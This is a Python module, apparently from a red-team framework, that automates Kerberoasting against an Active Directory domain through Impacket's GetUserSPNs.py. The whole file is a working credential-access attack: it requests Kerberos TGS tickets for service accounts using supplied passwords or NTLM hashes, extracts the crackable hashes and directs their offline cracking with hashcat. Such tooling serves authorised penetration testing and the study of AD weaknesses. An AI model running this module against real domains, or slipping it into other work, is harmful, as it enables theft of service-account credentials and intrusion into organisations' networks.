"""
RedTeam Framework - Module: active_directory/kerberoast
Kerberoasting attack via Impacket's GetUserSPNs.py
"""

from __future__ import annotations

import re
from typing import Any, Dict, List

from framework.modules.base import BaseModule, Finding, ModuleResult, Severity


class KerberoastModule(BaseModule):

    def info(self) -> Dict[str, Any]:
        return {
            "name": "kerberoast",
            "description": (
                "Extract Kerberos TGS tickets for service accounts (SPNs) and "
                "output them in hashcat/john-crackable format using Impacket."
            ),
            "author": "RTF Core Team",
            "category": "active_directory",
            "version": "1.0",
            "references": [
                "https://github.com/fortra/impacket",
                "https://attack.mitre.org/techniques/T1558/003/",
            ],
            "cve": [],
            "tags": ["kerberos", "credential-access"],
        }

    def _declare_options(self) -> None:
        self._register_option("domain", "AD domain FQDN", required=True)
        self._register_option("dc_ip", "Domain Controller IP", required=True)
        self._register_option("username", "Domain username", required=True)
        self._register_option("password", "Domain password (or use hashes)", required=False, default="")
        self._register_option("hashes", "NTLM hashes LM:NT (optional, alternative to password)", required=False, default="")
        self._register_option("output_file", "Save hashes to file for offline cracking", required=False, default="")
        self._register_option("request", "Actually request TGS tickets (not just list SPNs)", required=False, default=True, type=bool)
        self._register_option("timeout", "Timeout in seconds", required=False, default=120, type=int)

    async def run(self) -> ModuleResult:
        domain: str = self.get("domain")
        dc_ip: str = self.get("dc_ip")
        username: str = self.get("username")
        password: str = self.get("password")
        hashes: str = self.get("hashes")
        output_file: str = self.get("output_file")
        request: bool = self.get("request")
        timeout: int = self.get("timeout")

        if not password and not hashes:
            return ModuleResult(success=False, error="Either 'password' or 'hashes' must be provided.")

        # Try impacket's GetUserSPNs
        self.require_tool("GetUserSPNs.py")

        cmd = [
            "GetUserSPNs.py",
            f"{domain}/{username}",
            "-dc-ip", dc_ip,
        ]

        if password:
            cmd += ["-p", password]
        elif hashes:
            cmd += ["-hashes", hashes]

        if request:
            cmd += ["-request"]

        if output_file:
            cmd += ["-outputfile", output_file]

        stdout, stderr, rc = await self.run_command_async(cmd, timeout=timeout)

        # Parse SPNs and hashes from output
        spns: List[Dict] = []
        hashes_found: List[str] = []

        for line in stdout.splitlines():
            line = line.strip()
            # SPN listing lines: ServicePrincipalName  Name  ...
            if re.match(r"^\S+/\S+", line) and not line.startswith("$krb5tgs"):
                parts = re.split(r"\s{2,}", line)
                if len(parts) >= 2:
                    spns.append({"spn": parts[0], "account": parts[1]})
            # Hash lines
            if line.startswith("$krb5tgs$"):
                hashes_found.append(line)

        findings: List[Finding] = []
        for spn_info in spns:
            findings.append(
                self.make_finding(
                    title=f"Kerberoastable account: {spn_info['account']}",
                    target=domain,
                    severity=Severity.HIGH,
                    description=(
                        f"Service account '{spn_info['account']}' has an SPN registered "
                        f"({spn_info['spn']}) and may be vulnerable to offline password cracking."
                    ),
                    evidence=spn_info,
                    tags=["kerberoast", "active_directory", "credential-access"],
                )
            )

        if hashes_found:
            findings.append(
                self.make_finding(
                    title=f"Kerberos TGS hashes obtained ({len(hashes_found)} tickets)",
                    target=domain,
                    severity=Severity.CRITICAL,
                    description="TGS hashes captured. Use hashcat mode 13100 for offline cracking.",
                    evidence={"hash_count": len(hashes_found), "sample": hashes_found[0][:80] + "..."},
                    tags=["kerberoast", "hash", "credential-access"],
                )
            )

        return ModuleResult(
            success=True,
            output={
                "spns_found": len(spns),
                "hashes_captured": len(hashes_found),
                "spns": spns,
                "output_file": output_file,
            },
            findings=findings,
            raw_output=stdout,
        )
